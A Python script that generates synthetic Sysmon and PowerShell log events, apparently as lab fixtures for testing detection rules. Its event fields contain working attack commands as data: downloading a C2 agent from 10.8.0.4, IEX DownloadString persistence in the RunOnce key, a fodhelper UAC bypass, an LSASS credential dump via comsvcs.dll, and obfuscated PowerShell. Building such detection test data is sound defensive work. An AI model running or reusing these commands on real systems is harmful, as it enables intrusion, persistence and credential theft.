import json
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CMD = r"C:\Windows\System32\cmd.exe"
AG = r"C:\Users\Public\splunkd.exe"
n = [0]
def sysmon(eid, name, **ed):
    n[0] += 1
    base = {"utcTime": "2026-12-19 10:00:%02d.000" % n[0], "processGuid": "{a1b2c3d4-0000-0000-0000-%012d}" % n[0],
            "processId": str(4000 + n[0]), "user": "DESKTOP-P4\\student", "integrityLevel": "Medium"}
    base.update(ed)
    ev = {"win": {"system": {"providerName": "Microsoft-Windows-Sysmon", "providerGuid": "{5770385f-c22a-43e0-bf4c-06f5698ffbd9}",
          "eventID": str(eid), "version": "5", "level": "4", "task": str(eid), "opcode": "0", "keywords": "0x8000000000000000",
          "systemTime": "2026-12-19T10:00:%02d.0000000Z" % n[0], "eventRecordID": str(10000 + n[0]), "processID": "3000", "threadID": "3100",
          "channel": "Microsoft-Windows-Sysmon/Operational", "computer": "DESKTOP-P4", "severityValue": "INFORMATION",
          "message": "\"Sysmon event\""}, "eventdata": base}}
    return {"name": name, "log_format": "eventchannel", "location": "EventChannel", "event": ev}
def p1(name, cmd, image=PS, parent=AG, pcmd=AG + " -server http://10.8.0.4:8888 -group red", **kw):
    full = ('powershell.exe -ExecutionPolicy Bypass -C "%s"' % cmd) if image == PS and not cmd.lower().startswith(("powershell", "\"c:")) else cmd
    d = dict(image=image, commandLine=full, parentImage=parent, parentCommandLine=pcmd,
             originalFileName=image.split("\\")[-1].upper(), currentDirectory="C:\\Users\\Public\\",
             hashes="SHA256=DE96A6E69944335375DC1AC238336066889D9FFC7D73628EF4FE1B1B160AB32C")
    d.update(kw)
    return sysmon(1, name, **d)
def ps4104(name, text):
    n[0] += 1
    ev = {"win": {"system": {"providerName": "Microsoft-Windows-PowerShell", "providerGuid": "{a0c1853b-5c40-4b15-8766-3cf1c58f985a}",
          "eventID": "4104", "version": "1", "level": "5", "task": "2", "opcode": "15", "keywords": "0x0", "systemTime": "2026-12-19T10:01:%02d.0Z" % n[0],
          "eventRecordID": str(20000 + n[0]), "processID": "5000", "threadID": "5100", "channel": "Microsoft-Windows-PowerShell/Operational",
          "computer": "DESKTOP-P4", "severityValue": "VERBOSE", "message": "\"Creating Scriptblock text (1 of 1)\""},
          "eventdata": {"messageNumber": "1", "messageTotal": "1", "scriptBlockText": text, "scriptBlockId": "0f8c2c3e-1111-2222-3333-%012d" % n[0]}}}
    return {"name": name, "log_format": "eventchannel", "location": "EventChannel", "event": ev}
OBF = """$cmDwhy =[TyPe]("{0}{1}" -f 'S','TrING')  ;   $pz2Sb0  =[TYpE]("{1}{0}{2}"-f'nv','cO','ert')  ;  &("{0}{2}{3}{1}{4}" -f'In','SiO','vOKe-EXp','ReS','n') (  (&("{1}{2}{0}"-f'blE','gET-','vaRIA')  ('CMdw'+'h'+'y'))."v`ALUe"::("{1}{0}" -f'iN','jO').Invoke('',( (127, 162,151, 164,145 ,55 , 110 ,157 ,163)| .('%') { ( [CHAR] (  $Pz2sB0::"t`OinT`16"(( [sTring]${_}) ,8)))})) )"""
B64 = "JgAgACgAZwBjAG0AIAAoACcAaQBlAHsAMAB9ACcAIAAtAGYAIAAnAHgAJwApACkAIAAoACIAVwByACIAKwAiAGkAdAAiACsAIgBlAC0ASAAiACsAIgBvAHMAdAAgACcASAAiACsAIgBlAGwAIgArACIAbABvACwAIABmAHIAIgArACIAbwBtACAAUAAiACsAIgBvAHcAIgArACIAZQByAFMAIgArACIAaAAiACsAIgBlAGwAbAAhACcAIgApAA=="
ev = [
 p1("deploy sandcat", "$server='http://10.8.0.4:8888';$url=\"$server/file/download\";$wc=New-Object System.Net.WebClient;$wc.Headers.add('platform','windows');$wc.Headers.add('file','sandcat.go');$data=$wc.DownloadData($url);[io.file]::WriteAllBytes('C:\\Users\\Public\\splunkd.exe',$data)", parent=CMD, pcmd="cmd.exe"),
 sysmon(3, "sandcat beacon 8888", image=AG, protocol="tcp", initiated="true", sourceIp="10.8.0.5", sourcePort="50123", destinationIp="10.8.0.4", destinationPort="8888", destinationPortName="-", sourceIsIpv6="false", destinationIsIpv6="false"),
 p1("w1 net user", "net user;get-localuser;get-localgroupmember -group Users;cmdkey.exe /list;ls C:/Users;get-childitem C:\\Users\\;dir C:\\Users\\;get-localgroup;net localgroup"),
 p1("w1 net.exe child", "\"C:\\Windows\\system32\\net.exe\" user", image="C:\\Windows\\System32\\net.exe", parent=PS, pcmd="powershell.exe -ExecutionPolicy Bypass -C \"net user\""),
 p1("w1 os discovery", "Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version, ServicePackMajorVersion, OSArchitecture, CSName, WindowsDirectory | Out-null"),
 p1("w2 powershell -e", "powershell.exe -e  " + B64, image=PS, parent=CMD, pcmd="cmd.exe /C powershell.exe -e  " + B64),
 p1("w2 obfuscated", OBF),
 ps4104("w2 4104 obfuscated", OBF),
 p1("w3 RunOnce cmdline", "$RunOnceKey = \"HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce\"; set-itemproperty $RunOnceKey \"NextRun\" 'powershell.exe \"IEX (New-Object Net.WebClient).DownloadString(`\"https://github.com/redcanaryco/atomic-red-team/raw/master/atomics/T1547.001/src/Discovery.bat`\")\"'", integrityLevel="High"),
 sysmon(13, "w3 RunOnce Sysmon13", eventType="SetValue", image=PS, targetObject="HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\NextRun", details="powershell.exe \"IEX (New-Object Net.WebClient).DownloadString(`\"https://github.com/redcanaryco/atomic-red-team/raw/master/atomics/T1547.001/src/Discovery.bat`\")\"", ruleName="technique_id=T1060,technique_name=Registry Run Keys / Start Folder"),
 p1("w3 schtasks", "cmd.exe /C SCHTASKS /Create /SC ONCE /TN spawn /TR C:\\windows\\system32\\cmd.exe /ST 20:10", image=CMD),
 p1("w3 schtasks.exe child", "SCHTASKS  /Create /SC ONCE /TN spawn /TR C:\\windows\\system32\\cmd.exe /ST 20:10", image="C:\\Windows\\System32\\schtasks.exe", parent=CMD, pcmd="cmd.exe /C SCHTASKS /Create /SC ONCE /TN spawn /TR C:\\windows\\system32\\cmd.exe /ST 20:10"),
 p1("w5 fodhelper reg", 'New-Item "HKCU:\\software\\classes\\ms-settings\\shell\\open\\command" -Force; New-ItemProperty "HKCU:\\software\\classes\\ms-settings\\shell\\open\\command" -Name "DelegateExecute" -Value "" -Force; Set-ItemProperty "HKCU:\\software\\classes\\ms-settings\\shell\\open\\command" -Name "(default)" -Value "C:\\Windows\\System32\\cmd.exe" -Force; Start-Process "C:\\Windows\\System32\\fodhelper.exe"'),
 sysmon(13, "w5 fodhelper Sysmon13", eventType="SetValue", image=PS, targetObject="HKU\\S-1-5-21-1111-2222-3333-1001_Classes\\ms-settings\\shell\\open\\command\\DelegateExecute", details="(Empty)"),
 sysmon(13, "w5 fodhelper Sysmon13 default", eventType="SetValue", image=PS, targetObject="HKU\\S-1-5-21-1111-2222-3333-1001_Classes\\ms-settings\\shell\\open\\command\\(Default)", details="C:\\Windows\\System32\\cmd.exe"),
 p1("w5 fodhelper.exe start", "\"C:\\Windows\\System32\\fodhelper.exe\"", image="C:\\Windows\\System32\\fodhelper.exe", parent=PS, pcmd="powershell.exe", integrityLevel="High"),
 p1("w5 cmd child of fodhelper", "\"C:\\Windows\\System32\\cmd.exe\"", image=CMD, parent="C:\\Windows\\System32\\fodhelper.exe", pcmd="\"C:\\Windows\\System32\\fodhelper.exe\"", integrityLevel="High"),
 p1("w6 comsvcs ps", "C:\\Windows\\System32\\rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump (Get-Process lsass).id $env:TEMP\\lsass-comsvcs.dmp full", integrityLevel="High"),
 p1("w4 rundll32 child", "\"C:\\Windows\\System32\\rundll32.exe\" C:\\windows\\System32\\comsvcs.dll MiniDump 712 C:\\Users\\student\\AppData\\Local\\Temp\\lsass-comsvcs.dmp full", image="C:\\Windows\\System32\\rundll32.exe", parent=PS, pcmd="powershell.exe -ExecutionPolicy Bypass -C \"C:\\Windows\\System32\\rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump (Get-Process lsass).id $env:TEMP\\lsass-comsvcs.dmp full\"", integrityLevel="High"),
 sysmon(10, "w4 lsass access (evt10)", sourceImage="C:\\Windows\\System32\\rundll32.exe", targetImage="C:\\Windows\\system32\\lsass.exe", grantedAccess="0x1fffff", sourceProcessGUID="{x}", targetProcessGUID="{y}", sourceProcessId="6000", targetProcessId="712", callTrace="C:\\Windows\\SYSTEM32\\ntdll.dll+9d204|C:\\Windows\\System32\\dbgcore.DLL+1234|C:\\windows\\System32\\comsvcs.dll+5678", sourceUser="DESKTOP-P4\\student", targetUser="NT AUTHORITY\\SYSTEM"),
 sysmon(11, "w4 dmp file (evt11)", image="C:\\Windows\\System32\\rundll32.exe", targetFilename="C:\\Users\\student\\AppData\\Local\\Temp\\lsass-comsvcs.dmp", creationUtcTime="2026-12-19 10:00:30.000"),
 p1("w5 DownloadFile", "(New-Object System.Net.WebClient).DownloadFile(\"http://10.8.0.4:8000/testfile.sh\", \"$env:TEMP\\testfile.sh\")"),
 p1("w5 UA HttpBrowser", "Invoke-WebRequest http://10.8.0.4:8000 -UserAgent \"HttpBrowser/1.0\" -UseBasicParsing | out-null;Invoke-WebRequest http://10.8.0.4:8000 -UserAgent \"Wget/1.9+cvs-stable (Red Hat modified)\" -UseBasicParsing | out-null"),
 sysmon(3, "w5 powershell -> 10.8.0.4:8000", image=PS, protocol="tcp", initiated="true", sourceIp="10.8.0.5", sourcePort="50200", destinationIp="10.8.0.4", destinationPort="8000", sourceIsIpv6="false", destinationIsIpv6="false"),
 sysmon(11, "w5 file testfile.sh", image=PS, targetFilename="C:\\Users\\student\\AppData\\Local\\Temp\\testfile.sh", creationUtcTime="2026-12-19 10:00:40.000"),
]
for e in ev: print(json.dumps(e))
